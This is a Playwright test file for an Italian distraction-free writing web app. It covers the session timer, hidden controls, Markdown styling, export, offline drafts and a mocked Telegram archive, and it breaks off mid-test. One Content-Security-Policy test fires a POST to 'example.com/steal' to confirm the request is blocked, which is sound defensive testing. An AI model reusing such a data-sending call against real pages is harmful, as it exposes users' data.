import { expect, test, type Page } from '@playwright/test';

/** Everything the app keeps in IndexedDB, by key. */
async function readStore(page: Page): Promise<Record<string, unknown>> {
  return page.evaluate(
    () =>
      new Promise((resolve, reject) => {
        const open = indexedDB.open('undurable-words');
        open.onerror = () => reject(open.error);
        open.onsuccess = () => {
          const db = open.result;
          const out: Record<string, unknown> = {};
          const tx = db.transaction('kv');
          const store = tx.objectStore('kv');
          const cursor = store.openCursor();
          cursor.onsuccess = () => {
            const c = cursor.result;
            if (c) {
              out[String(c.key)] = c.value;
              c.continue();
            } else {
              db.close();
              resolve(out);
            }
          };
        };
      }),
  );
}

const page$ = (page: Page) => page.locator('textarea.input');

async function write(page: Page, text: string) {
  await page$(page).focus();
  await page.keyboard.type(text);
}

/** The controls are hidden while writing; the bottom edge brings them back. */
async function toEdge(page: Page) {
  const { height } = page.viewportSize()!;
  await page.mouse.move(100, 200);
  await page.mouse.move(120, height - 90);
}

/** The icons bottom left sit behind a dot; this opens them. */
async function tools(page: Page) {
  const dot = page.locator('.dot');
  if ((await dot.getAttribute('aria-expanded')) !== 'true') await dot.click();
  await expect(dot).toHaveAttribute('aria-expanded', 'true');
}

async function finishWriting(page: Page) {
  await toEdge(page);
  await page.getByRole('button', { name: 'Ho finito' }).click();
}

/** Write and finish: lands on End. */
async function throughToEnd(page: Page, text: string) {
  await write(page, text);
  await finishWriting(page);
  await expect(page.getByRole('heading', { name: 'A domani.' })).toBeVisible({ timeout: 10_000 });
}

test('1. first run is a blank sheet, focused, with a dot as the only control, which opens the icons', async ({ page }) => {
  await page.goto('/');
  await expect(page$(page)).toBeFocused();
  await expect(page.locator('.sheet.focus .caret')).toHaveCSS('opacity', '1');
  await expect(page.locator('.caret')).toHaveCSS('animation-name', 'none');
  await expect(page.locator('.view')).toHaveText('');
  await expect(page.locator('#root button:visible')).toHaveText(['']);
  await expect(page.locator('.dot')).toHaveAccessibleName('Mostra i comandi');
  expect((await page.locator('#root').innerText()).trim()).toBe('');
  await tools(page);
  await expect(page.locator('.dot')).toHaveAccessibleName('Nascondi i comandi');
  await expect(page.locator('#root button:visible')).toHaveText(['', '', '', '', '', '']);
  await expect(page.getByRole('button', { name: "Che cos'è Undurable Words" })).toBeVisible();
  await expect(page.getByRole('button', { name: 'Durata della sessione: 10 min' })).toBeVisible();
  await expect(page.getByRole('button', { name: /^Flusso di coscienza/ })).toBeVisible();
  await expect(page.getByRole('button', { name: 'Apri un testo (.md o .txt)' })).toBeVisible();
  await expect(page.getByRole('button', { name: 'Schermo intero' })).toBeVisible();
  await page.keyboard.press('Escape');
  await expect(page.locator('#root button:visible')).toHaveText(['']);
});

test('the "?" opens the about page over the sheet and closes back onto it', async ({ page }) => {
  await page.goto('/');
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  const about = page.getByRole('dialog', { name: 'Undurable Words' });
  await expect(about).toBeVisible();
  await expect(about).toContainText('Qui si viene a scrivere e basta.');
  await about.getByRole('button', { name: 'English' }).click();
  await expect(about).toContainText('You come here to write, and that is all.');
  await expect(page.locator('html')).toHaveAttribute('lang', 'en');
  await expect.poll(async () => ((await readStore(page)) as { state?: { settings: { locale: string } } }).state?.settings.locale).toBe('en');
  await about.getByRole('button', { name: 'Italiano' }).click();
  await expect(about).toContainText('Qui si viene a scrivere e basta.');
  await page.getByRole('button', { name: 'Torna al foglio' }).click();
  await expect(about).toBeHidden();
  await expect(page$(page)).toBeFocused();
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await page.keyboard.press('Escape');
  await expect(about).toBeHidden();
  await expect(page$(page)).toBeFocused();
  await write(page, 'Via.');
  await expect(page.getByRole('button', { name: "Che cos'è Undurable Words" })).toHaveCount(0);
});

test('the about page switches between light and dark, remembered', async ({ page }) => {
  await page.emulateMedia({ colorScheme: 'light' });
  await page.goto('/');
  const sheet = page.locator('section.write');
  await expect(sheet).toHaveCSS('background-color', 'rgb(245, 248, 248)');
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  const theme = page.getByRole('group', { name: 'Tema' });
  await expect(theme.getByRole('button', { name: 'Automatico' })).toHaveAttribute('aria-pressed', 'true');
  await theme.getByRole('button', { name: 'Scuro' }).click();
  await expect(page.locator('html')).toHaveAttribute('data-theme', 'dark');
  await expect(sheet).toHaveCSS('background-color', 'rgb(20, 29, 33)');
  await expect.poll(async () => ((await readStore(page)) as { state?: { settings: { theme?: string } } }).state?.settings.theme).toBe('dark');
  await page.reload();
  await expect(page.locator('html')).toHaveAttribute('data-theme', 'dark');
  await expect(page.locator('meta[name="theme-color"]').first()).toHaveAttribute('content', '#141D21');
  // Automatico follows the system again.
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await page.getByRole('group', { name: 'Tema' }).getByRole('button', { name: 'Automatico' }).click();
  await expect(page.locator('html')).not.toHaveAttribute('data-theme', /.*/);
  await page.emulateMedia({ colorScheme: 'dark' });
  await expect(sheet).toHaveCSS('background-color', 'rgb(20, 29, 33)');
});

test('the stopwatch sets the session length, remembered, and hides once writing starts', async ({ page }) => {
  await page.clock.install();
  await page.goto('/');
  const watch = page.locator('.duration .icon');
  await tools(page);
  await watch.click();
  await expect(page.locator('.duration-menu button')).toHaveText(['5 min', '10 min', '20 min', 'Senza limite']);
  await page.getByRole('button', { name: '5 min' }).click();
  await expect(page.locator('.duration-menu')).toHaveCount(0);
  await expect(page$(page)).toBeFocused();
  await page.reload();
  await tools(page);
  await expect(page.getByRole('button', { name: 'Durata della sessione: 5 min' })).toBeVisible();
  await write(page, 'Breve.');
  await expect(watch).toHaveCount(0);
  await page.clock.fastForward(301_000);
  await expect(page.getByText('Tempo. Puoi fermarti qui.')).toBeVisible();
});

test('with no limit there is no time line and no time-up', async ({ page }) => {
  await page.clock.install();
  await page.goto('/');
  await tools(page);
  await page.locator('.duration .icon').click();
  await page.getByRole('button', { name: 'Senza limite' }).click();
  await write(page, 'Senza fretta.');
  await expect(page.locator('.bar.on')).toHaveCount(0);
  await page.clock.fastForward(3 * 3600_000);
  await expect(page.getByText('Tempo. Puoi fermarti qui.')).toHaveCount(0);
  await finishWriting(page);
  await expect(page.getByRole('heading', { name: 'A domani.' })).toBeVisible();
});

test('2. typing starts the timer and hides every control until the pointer nears the bottom edge', async ({ page }) => {
  await page.goto('/');
  await expect(page.locator('.bar.on')).toHaveCount(0);
  await write(page, 'C');
  await expect(page.locator('.bar.on')).toHaveCount(1);
  await expect(page.locator('.controls')).toHaveCSS('opacity', '0');
  await page.mouse.move(100, 200);
  await page.mouse.move(120, 220);
  await expect(page.locator('.controls')).toHaveCSS('opacity', '0');
  await toEdge(page);
  await expect(page.locator('.controls')).toHaveCSS('opacity', '1');
  await expect(page.locator('.controls button')).toHaveText(['', '', 'Copia', 'Esporta (.md)', 'Ho finito']);
  await expect(page.locator('.controls .icon')).not.toBeVisible();
  await tools(page);
  await expect(page.locator('.controls .icon')).toHaveAccessibleName('Schermo intero');
  await page.mouse.move(120, 220);
  await expect(page.locator('.controls')).toHaveCSS('opacity', '0');
});

test('a tap brings the controls back', async ({ browser }) => {
  const context = await browser.newContext({ hasTouch: true, isMobile: true, viewport: { width: 412, height: 800 } });
  const page = await context.newPage();
  await page.goto('http://localhost:4173/');
  await write(page, 'C');
  await expect(page.locator('.controls')).toHaveCSS('opacity', '0');
  await page.touchscreen.tap(200, 300);
  await expect(page.locator('.controls')).toHaveCSS('opacity', '1');
  await context.close();
});

test('the text can be copied and exported while writing', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await page.goto('/');
  await write(page, 'Prima riga.\nSeconda riga.');
  await toEdge(page);
  await page.getByRole('button', { name: 'Copia' }).click();
  await expect(page.getByRole('button', { name: 'Copiato' })).toBeVisible();
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe('Prima riga.\nSeconda riga.');
  const [download] = await Promise.all([page.waitForEvent('download'), page.getByRole('button', { name: 'Esporta (.md)' }).click()]);
  const content = (await import('node:fs')).readFileSync(await download.path(), 'utf8');
  expect(content).toMatch(/^# Undurable Words · \d{4}-\d{2}-\d{2}\n\nPrima riga\.\nSeconda riga\.\n$/);
  await expect(page$(page)).toHaveValue('Prima riga.\nSeconda riga.');
});

test('a .md or .txt opened before writing fills the sheet; the clock waits for the first keystroke', async ({ page }) => {
  await page.clock.install();
  await page.goto('/');
  await tools(page);
  const [chooser] = await Promise.all([page.waitForEvent('filechooser'), page.getByRole('button', { name: 'Apri un testo (.md o .txt)' }).click()]);
  await chooser.setFiles({
    name: 'vecchio.md',
    mimeType: 'text/markdown',
    buffer: Buffer.from('\uFEFF# Undurable Words · 2026-12-20\r\n\r\n# Titolo\r\nUna riga.\r\n'),
  });
  await expect(page$(page)).toHaveValue('# Titolo\nUna riga.');
  await expect(page.locator('.view')).toHaveText('# Titolo\nUna riga.');
  await expect(page$(page)).toBeFocused();
  await expect(page.locator('.bar.on')).toHaveCount(0);
  await expect(page.locator('.dot')).toHaveAttribute('aria-expanded', 'false');
  await page.keyboard.type(' Due.');
  await expect(page$(page)).toHaveValue('# Titolo\nUna riga. Due.');
  await expect(page.locator('.bar.on')).toHaveCount(1);
  await expect(page.getByRole('button', { name: /^Apri un testo/ })).toHaveCount(0);
});

test('a page emptied by deleting leaves no draft', async ({ page }) => {
  await page.clock.install();
  await page.goto('/');
  await write(page, 'Ciao');
  await page.clock.fastForward(6_000);
  await expect.poll(async () => Object.keys(await readStore(page))).toContain('draft');
  await page.keyboard.press('Control+Backspace');
  await page.clock.fastForward(6_000);
  await expect.poll(async () => Object.keys(await readStore(page))).not.toContain('draft');
});

test('full screen toggles and leaves the caret on the page', async ({ page }) => {
  await page.goto('/');
  await tools(page);
  await page.getByRole('button', { name: 'Schermo intero' }).click();
  await expect.poll(() => page.evaluate(() => document.fullscreenElement !== null)).toBe(true);
  await expect(page$(page)).toBeFocused();
  await page.keyboard.type('Scrivo subito.');
  await expect(page$(page)).toHaveValue('Scrivo subito.');
  await toEdge(page);
  await tools(page);
  await page.getByRole('button', { name: 'Esci da schermo intero' }).click();
  await expect.poll(() => page.evaluate(() => document.fullscreenElement !== null)).toBe(false);
});

test('3. ordinary sessions edit freely: caret, click, selection, paste, undo', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await page.goto('/');
  await write(page, 'Ciao mondo');
  await page.keyboard.press('Home');
  await page.keyboard.type('Oh, ');
  await expect(page$(page)).toHaveValue('Oh, Ciao mondo');
  await page.keyboard.press('End');
  await page.keyboard.press('Backspace');
  await expect(page$(page)).toHaveValue('Oh, Ciao mond');
  await page.keyboard.press('Control+Backspace');
  await expect(page$(page)).toHaveValue('Oh, Ciao ');
  await page.keyboard.type('mondo');

  // A click in the view puts the caret where the text is drawn.
  const at = await page.evaluate(() => {
    const t = document.querySelector('.view span')!;
    const walker = document.createTreeWalker(t, NodeFilter.SHOW_TEXT);
    const node = walker.nextNode()!;
    const r = document.createRange();
    r.setStart(node, 4);
    r.setEnd(node, 5);
    const b = r.getBoundingClientRect();
    return { x: b.left + 1, y: b.top + b.height / 2 };
  });
  await page.mouse.click(at.x, at.y);
  await page.keyboard.type('bel ');
  await expect(page$(page)).toHaveValue('Oh, bel Ciao mondo');

  // Selection is drawn, and typing replaces it.
  await page.keyboard.press('Shift+Home');
  await expect(page.locator('.view .sel')).toHaveText('Oh, bel ');
  await page.keyboard.type('Sì, ');
  await expect(page$(page)).toHaveValue('Sì, Ciao mondo');

  await page.keyboard.press('Control+End');
  await page.evaluate(() => navigator.clipboard.writeText(' incollato'));
  await page.keyboard.press('Control+V');
  await expect(page$(page)).toHaveValue('Sì, Ciao mondo incollato');
  await page.keyboard.press('Control+Z');
  await expect(page$(page)).toHaveValue('Sì, Ciao mondo');
});

test('4. time-up, then 5 more minutes', async ({ page }) => {
  await page.clock.install();
  await page.goto('/');
  await write(page, 'Una frase.');
  await page.clock.fastForward(601_000);
  await expect(page.getByText('Tempo. Puoi fermarti qui.')).toBeVisible();
  await page.getByRole('button', { name: 'Ancora 5 minuti' }).click();
  await expect(page.getByText('Tempo. Puoi fermarti qui.')).toHaveCount(0);
  await page.clock.fastForward(301_000);
  await expect(page.getByText('Tempo. Puoi fermarti qui.')).toBeVisible();
});

test('5. End offers only copy, download and send; the next session opens blank', async ({ page }) => {
  await page.goto('/');
  await throughToEnd(page, 'Prima frase. Seconda frase.');
  const end = page.getByRole('region', { name: 'Fine sessione' });
  // No Web Share in this browser: no "Condividi".
  await expect(end.getByRole('button')).toHaveText([/Scarica il testo/, 'Copia il testo', /Fatto|Simula domani/]);
  await expect(page.getByRole('complementary')).toHaveCount(0);

  await expect.poll(async () => Object.keys(await readStore(page))).toEqual(['state']);
  await page.getByRole('button', { name: /Fatto|Simula domani/ }).click();
  await expect(page$(page)).toHaveValue('');
  await expect(page$(page)).toBeFocused();
  const store = await readStore(page);
  expect(Object.keys(store)).toEqual(['state']);
  expect(JSON.stringify(store)).not.toContain('frase');
  expect(await page.evaluate(() => localStorage.length)).toBe(0);

  await page.reload();
  await expect(page$(page)).toHaveValue('');
});

test('7. End downloads the .md and copies the text, without network', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await page.goto('/');
  await throughToEnd(page, 'Prima frase.\nSeconda frase.');

  const requests: string[] = [];
  page.on('request', (r) => requests.push(r.url()));
  const [download] = await Promise.all([page.waitForEvent('download'), page.getByRole('button', { name: /Scarica il testo/ }).click()]);
  expect(download.suggestedFilename()).toMatch(/^undurable-words-\d{4}-\d{2}-\d{2}-\d{4}\.md$/);
  const path = await download.path();
  const content = (await import('node:fs')).readFileSync(path, 'utf8');
  expect(content).toBe(`# Undurable Words · ${download.suggestedFilename().slice(16, 26)}\n\nPrima frase.\nSeconda frase.\n`);

  await page.getByRole('button', { name: 'Copia il testo' }).click();
  await expect(page.getByRole('button', { name: 'Copiato' })).toBeVisible();
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe('Prima frase.\nSeconda frase.');
  expect(requests.filter((u) => !u.startsWith('blob:'))).toEqual([]);
});

test('"Condividi" hands a .txt to the system share sheet, without network', async ({ page }) => {
  await page.addInitScript(() => {
    const w = window as unknown as { shared: { name: string; text: string }[] };
    w.shared = [];
    Object.defineProperty(navigator, 'canShare', { value: () => true, configurable: true });
    Object.defineProperty(navigator, 'share', {
      configurable: true,
      value: async (data: ShareData) => {
        // As Chrome does: `.md` is not on its list, whatever canShare says.
        if (data.files?.some((f) => !f.name.endsWith('.txt') || f.type !== 'text/plain')) throw new DOMException('Permission denied', 'NotAllowedError');
        for (const f of data.files ?? []) w.shared.push({ name: f.name, text: await f.text() });
      },
    });
  });
  await page.goto('/');
  await throughToEnd(page, 'Prima frase.\nSeconda frase.');
  const requests: string[] = [];
  page.on('request', (r) => requests.push(r.url()));
  await page.getByRole('button', { name: 'Condividi il testo' }).click();
  await expect(page.getByRole('button', { name: 'Condiviso' })).toBeVisible();
  const shared = await page.evaluate(() => (window as unknown as { shared: { name: string; text: string }[] }).shared);
  expect(shared).toHaveLength(1);
  expect(shared[0].name).toMatch(/^undurable-words-.*\.txt$/);
  expect(shared[0].text).toContain('Prima frase.\nSeconda frase.');
  expect(requests).toEqual([]);
});

test('8. reload mid-session recovers the draft', async ({ page }) => {
  await page.clock.install();
  await page.goto('/');
  await write(page, 'Non voglio perdere questa frase.');
  await page.clock.fastForward(6_000); // one autosave
  await expect.poll(async () => Object.keys(await readStore(page))).toContain('draft');

  await page.reload();
  await expect(page.getByRole('heading', { name: 'Hai una sessione interrotta' })).toBeVisible();
  await page.getByRole('button', { name: 'Chiudi la sessione' }).click();
  await expect(page.getByRole('heading', { name: 'A domani.' })).toBeVisible();
  await expect(page.getByText(/^5 parole in/)).toBeVisible();
  await expect.poll(async () => Object.keys(await readStore(page))).toEqual(['state']);
});

test('9. offline load works', async ({ page, context }) => {
  await page.goto('/');
  await page.evaluate(async () => {
    await navigator.serviceWorker.ready;
  });
  await context.setOffline(true);
  await page.reload();
  await expect(page$(page)).toBeFocused();
});

test('M0 data in localStorage moves to IndexedDB, and the old next line is not used', async ({ page }) => {
  await page.addInitScript(() => {
    if (sessionStorage.getItem('seeded')) return;
    sessionStorage.setItem('seeded', '1');
    localStorage.setItem('undurable-words:v1', JSON.stringify({ nextLine: 'Riga da M0.', seeds: [] }));
  });
  await page.goto('/');
  await expect(page$(page)).toHaveValue('');
  expect(await page.evaluate(() => localStorage.getItem('undurable-words:v1'))).toBeNull();
  await page.reload();
  await expect(page$(page)).toHaveValue('');
});

test('live Markdown styles headings, emphasis, lists and quotes without changing the text', async ({ page }) => {
  await page.goto('/');
  const text = '# Titolo\nUn **caffè** *caldo*.\n- voce\n> detto';
  await write(page, text);
  await expect(page$(page)).toHaveValue(text);
  const view = page.locator('.view');
  await expect(view.locator('.ln-h1')).toHaveText('# Titolo');
  await expect(view.locator('.md-b:not(.md-mark)')).toHaveText('caffè');
  await expect(view.locator('.md-i:not(.md-mark)')).toHaveText('caldo');
  await expect(view.locator('.ln-ul')).toHaveText('- voce');
  await expect(view.locator('.ln-quote')).toHaveText('> detto');
  await page.screenshot({ path: test.info().outputPath('markdown.png') });
});

const TOKEN = '123456789:AAHdqTcvCH1vGWJxfSeofSAs0K5PALDsaw';

/** Links a (mocked) Telegram bot from the about page, then goes back to the sheet. */
async function linkTelegram(page: Page) {
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await page.getByLabel('Token del bot').fill(TOKEN);
  await page.getByText('Preferisci scrivere la chat a mano?').click();
  await page.getByLabel(/Chat o canale/).fill('-1001234567890');
  await page.getByRole('button', { name: 'Collega', exact: true }).click();
  await expect(page.getByText('Collegato a -1001234567890.', { exact: false })).toBeVisible();
  await page.getByRole('button', { name: 'Torna al foglio' }).click();
  await expect(page$(page)).toBeFocused();
}

test('M5: a linked Telegram bot receives the session as a .md document', async ({ page }) => {
  const calls: { url: string; body: string }[] = [];
  await page.route('https://api.telegram.org/**', async (route) => {
    calls.push({ url: route.request().url(), body: route.request().postDataBuffer()?.toString('utf8') ?? '' });
    await route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true,"result":{}}', headers: { 'access-control-allow-origin': '*' } });
  });
  await page.goto('/');
  await linkTelegram(page);
  await throughToEnd(page, 'Prima frase.\nSeconda frase.');
  expect(calls.map((c) => c.url)).toEqual([`https://api.telegram.org/bot${TOKEN}/sendMessage`]);

  await page.getByRole('button', { name: 'Invia a Telegram' }).click();
  await expect(page.getByRole('button', { name: 'Inviato a Telegram' })).toBeVisible();
  const doc = calls[1];
  expect(doc.url).toBe(`https://api.telegram.org/bot${TOKEN}/sendDocument`);
  expect(doc.body).toContain('-1001234567890');
  expect(doc.body).toMatch(/filename="undurable-words-\d{4}-\d{2}-\d{2}-\d{4}-prima-frase-seconda-frase\.md"/);
  expect(doc.body).toContain('Prima frase.\nSeconda frase.');
  expect(Object.keys(await readStore(page))).not.toContain('outbox');
});

test('M5: the about page explains how to link another device, before and after linking', async ({ page }) => {
  await page.route('https://api.telegram.org/**', (route) =>
    route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true,"result":{}}', headers: { 'access-control-allow-origin': '*' } }),
  );
  const check = async () => {
    const help = page.getByText(/scrivi \/mybots a @BotFather/);
    await expect(help).toBeHidden();
    await page.getByText('Vuoi usarlo anche su un altro dispositivo?').click();
    await expect(help).toBeVisible();
  };
  await page.goto('/');
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await check();
  await page.reload();
  await linkTelegram(page);
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await check();
  await page.locator('.archive').screenshot({ path: test.info().outputPath('devices.png') });
});

test('M5: offline, the session waits in the outbox and goes when back online', async ({ page }) => {
  let online = true;
  const docs: string[] = [];
  await page.route('https://api.telegram.org/**', async (route) => {
    if (!online) return route.abort('internetdisconnected');
    if (route.request().url().endsWith('/sendDocument')) docs.push(route.request().postDataBuffer()?.toString('utf8') ?? '');
    await route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true}', headers: { 'access-control-allow-origin': '*' } });
  });
  await page.goto('/');
  await linkTelegram(page);
  await throughToEnd(page, 'Una frase da non perdere.');

  online = false;
  await page.getByRole('button', { name: 'Invia a Telegram' }).click();
  await expect(page.getByRole('button', { name: 'Partirà appena torni online' })).toBeVisible();
  const store = (await readStore(page)) as { outbox: { file: { content: string } }[] };
  expect(store.outbox).toHaveLength(1);
  expect(store.outbox[0].file.content).toContain('Una frase da non perdere.');

  online = true;
  await page.evaluate(() => window.dispatchEvent(new Event('online')));
  await expect.poll(async () => Object.keys(await readStore(page))).not.toContain('outbox');
  expect(docs).toHaveLength(1);
  expect(docs[0]).toContain('Una frase da non perdere.');
});

/** Turns "Flusso di coscienza" on, writes and finishes: the text goes to Telegram by itself. */
async function streamToEnd(page: Page, text: string) {
  await tools(page);
  const toggle = page.getByRole('button', { name: /^Flusso di coscienza/ });
  if ((await toggle.getAttribute('aria-pressed')) !== 'true') await toggle.click();
  await throughToEnd(page, text);
}

type Kept = { draft?: { text: string }; outbox?: { file: { content: string } }[] };

test('M5: a text sent by itself is stored at once, even while an earlier send hangs', async ({ page }) => {
  const docs: string[] = [];
  let hang = true;
  await page.route('https://api.telegram.org/**', async (route) => {
    if (route.request().url().endsWith('/sendDocument')) {
      if (hang) return; // Never answered.
      docs.push(route.request().postDataBuffer()?.toString('utf8') ?? '');
    }
    await route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true}', headers: { 'access-control-allow-origin': '*' } });
  });
  await page.goto('/');
  await linkTelegram(page);
  await throughToEnd(page, 'Primo testo.');
  await page.getByRole('button', { name: 'Invia a Telegram' }).click();
  await expect(page.getByRole('button', { name: 'Invio…' })).toBeVisible();
  await page.getByRole('button', { name: 'Fatto' }).click();

  await streamToEnd(page, 'Secondo testo.');
  await expect.poll(async () => ((await readStore(page)) as Kept).outbox?.map((i) => i.file.content).join('\n')).toContain('Secondo testo.');
  expect(await readStore(page)).not.toHaveProperty('draft');

  // The app closes before Telegram answers; the next launch sends both.
  hang = false;
  await page.reload();
  await expect.poll(async () => Object.keys(await readStore(page))).toEqual(['state']);
  expect(docs).toHaveLength(2);
  expect(docs[0]).toContain('Primo testo.');
  expect(docs[1]).toContain('Secondo testo.');
});

test('M5: when the outbox cannot be written, End says so and the draft stays until the text is safe', async ({ page }) => {
  const docs: string[] = [];
  await page.route('https://api.telegram.org/**', async (route) => {
    if (route.request().url().endsWith('/sendDocument')) docs.push(route.request().postDataBuffer()?.toString('utf8') ?? '');
    await route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true}', headers: { 'access-control-allow-origin': '*' } });
  });
  await page.goto('/');
  await linkTelegram(page);
  const breakOutbox = () =>
    page.evaluate(() => {
      const put = IDBObjectStore.prototype.put;
      const w = window as unknown as { repair: () => void };
      w.repair = () => void (IDBObjectStore.prototype.put = put);
      IDBObjectStore.prototype.put = function (value: unknown, key?: IDBValidKey) {
        if (key === 'outbox') throw new DOMException('Full', 'QuotaExceededError');
        return put.call(this, value, key);
      };
    });
  const failed = page.getByText(/Non sono riuscito a mettere il testo in coda/);

  // Closing the app there: the whole text comes back, and is sent.
  await breakOutbox();
  await streamToEnd(page, 'Da non perdere.');
  await expect(failed).toBeVisible();
  expect(((await readStore(page)) as Kept).draft?.text).toBe('Da non perdere.');
  await page.reload();
  await page.getByRole('button', { name: 'Chiudi la sessione' }).click();
  await expect(page.getByText('Il testo è partito per Telegram.')).toBeVisible();
  await expect.poll(async () => Object.keys(await readStore(page))).toEqual(['state']);
  expect(docs).toHaveLength(1);
  expect(docs[0]).toContain('Da non perdere.');

  // Trying again from End: once sent, no draft is left to send twice.
  await page.getByRole('button', { name: 'Fatto' }).click();
  await breakOutbox();
  await streamToEnd(page, 'Riprovo.');
  await expect(failed).toBeVisible();
  await page.getByRole('button', { name: 'Invia a Telegram' }).click();
  await expect(page.getByRole('button', { name: 'Non riuscito: riprova' })).toBeVisible();
  await page.evaluate(() => (window as unknown as { repair: () => void }).repair());
  await page.getByRole('button', { name: 'Non riuscito: riprova' }).click();
  await expect(page.getByText('Il testo è partito per Telegram.')).toBeVisible();
  await expect.poll(async () => Object.keys(await readStore(page))).toEqual(['state']);
  expect(docs).toHaveLength(2);

  // Leaving End after the warning deletes the text, as always.
  await page.getByRole('button', { name: 'Fatto' }).click();
  await breakOutbox();
  await streamToEnd(page, 'Lascio andare.');
  await expect(failed).toBeVisible();
  await page.getByRole('button', { name: 'Fatto' }).click();
  await expect.poll(async () => Object.keys(await readStore(page))).toEqual(['state']);
});

test('M5: the app finds the chat by itself once the user writes to the bot', async ({ page }) => {
  const calls: string[] = [];
  const methods: string[] = [];
  let written = false;
  await page.route('https://api.telegram.org/**', async (route) => {
    const url = new URL(route.request().url()).pathname;
    calls.push(url.slice(url.lastIndexOf('/') + 1));
    methods.push(route.request().method());
    const result = url.endsWith('/getMe')
      ? { id: 1, is_bot: true, username: 'mio_archivio_bot' }
      : url.endsWith('/getUpdates')
        ? written
          ? [
              { update_id: 1, message: { chat: { id: 42, type: 'private', first_name: 'Ada' } } },
              { update_id: 2, channel_post: { chat: { id: -1001234567890, type: 'channel', title: 'Archivio' } } },
            ]
          : []
        : {};
    await route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, result }), headers: { 'access-control-allow-origin': '*' } });
  });
  await page.goto('/');
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await expect(page.getByText(/scrivigli \/newbot/)).toBeVisible();
  await page.getByLabel('Token del bot').fill(TOKEN);
  await page.getByRole('button', { name: 'Avanti' }).click();
  await expect(page.getByText('Bot trovato: @mio_archivio_bot.')).toBeVisible();
  await expect(page.getByRole('link', { name: 'Apri @mio_archivio_bot su Telegram' })).toHaveAttribute('href', 'https://t.me/mio_archivio_bot');

  // Nothing written yet: the app says what to do.
  await page.getByRole('button', { name: 'Cerca la chat' }).click();
  await expect(page.getByText(/Non vedo ancora messaggi/)).toBeVisible();

  written = true;
  await page.getByRole('button', { name: 'Cerca la chat' }).click();
  await expect(page.getByRole('radio', { name: 'Archivio · canale' })).toBeChecked();
  await page.getByRole('radio', { name: 'Ada · chat con il bot' }).check();
  await page.getByRole('button', { name: 'Collega', exact: true }).click();
  await expect(page.getByText('Collegato a Ada.', { exact: false })).toBeVisible();
  expect(calls).toEqual(['getMe', 'getUpdates', 'getUpdates', 'sendMessage']);
  // Reads are plain GETs: an empty multipart POST is refused by Telegram (400).
  expect(methods.slice(0, 3)).toEqual(['GET', 'GET', 'GET']);
  const { state } = (await readStore(page)) as { state: { settings: { telegram?: { chatId: string; chatName?: string } } } };
  expect(state.settings.telegram).toMatchObject({ chatId: '42', chatName: 'Ada' });
});

test('the page may reach only itself and api.telegram.org (Content-Security-Policy)', async ({ page }) => {
  const violations: string[] = [];
  page.on('console', (m) => {
    if (/Content Security Policy/i.test(m.text())) violations.push(m.text());
  });
  const res = await page.goto('/');
  expect(res?.headers()['content-security-policy']).toContain("connect-src 'self' https://api.telegram.org");
  await write(page, 'Una frase.');
  expect(violations).toEqual([]);
  const elsewhere = await page.evaluate(() =>
    fetch('https://example.com/steal', { method: 'POST', body: 'x' }).then(
      () => 'sent',
      () => 'blocked',
    ),
  );
  expect(elsewhere).toBe('blocked');
  expect(violations.length).toBeGreaterThan(0);
});

test('M5: a refused test message says what to fix', async ({ page }) => {
  await page.route('https://api.telegram.org/**', (route) =>
    route.fulfill({ status: 400, contentType: 'application/json', body: '{"ok":false,"error_code":400,"description":"Bad Request: chat not found"}', headers: { 'access-control-allow-origin': '*' } }),
  );
  await page.goto('/');
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await page.getByLabel('Token del bot').fill(TOKEN);
  await page.getByText('Preferisci scrivere la chat a mano?').click();
  await page.getByLabel(/Chat o canale/).fill('@mio_nome');
  await page.getByRole('button', { name: 'Collega', exact: true }).click();
  await expect(page.getByText(/Telegram non trova questa chat/)).toBeVisible();
});

test('M5: a refused token is not linked', async ({ page }) => {
  await page.route('https://api.telegram.org/**', (route) =>
    route.fulfill({ status: 401, contentType: 'application/json', body: '{"ok":false}', headers: { 'access-control-allow-origin': '*' } }),
  );
  await page.goto('/');
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await page.getByLabel('Token del bot').fill(TOKEN);
  await page.getByText('Preferisci scrivere la chat a mano?').click();
  await page.getByLabel(/Chat o canale/).fill('@mio_archivio');
  await page.getByRole('button', { name: 'Collega', exact: true }).click();
  await expect(page.getByText(/Telegram non riconosce questo token/)).toBeVisible();
  const { state } = (await readStore(page)) as { state?: { settings: { telegram?: unknown } } };
  expect(state?.settings.telegram).toBeUndefined();
});

test('M5: without a linked bot, the "Flusso di coscienza" icon opens the linking instructions', async ({ page }) => {
  await page.goto('/');
  await tools(page);
  const icon = page.getByRole('button', { name: 'Flusso di coscienza: per attivarlo, collega prima un bot Telegram' });
  await icon.click();
  const archive = page.getByRole('region', { name: 'Archivio su Telegram' });
  await expect(archive).toBeFocused();
  await expect(archive.getByText('Archivio su Telegram', { exact: true })).toBeInViewport();
  await expect(archive.getByText('Flusso di coscienza: per attivarlo, collega prima un bot Telegram.')).toBeInViewport();
  await page.screenshot({ path: test.info().outputPath('needs-bot.png') });

  // Back on the sheet the mode is still off, and "?" opens the page at its top.
  await page.keyboard.press('Escape');
  await expect(page$(page)).toBeFocused();
  await expect(icon).not.toHaveAttribute('aria-pressed');
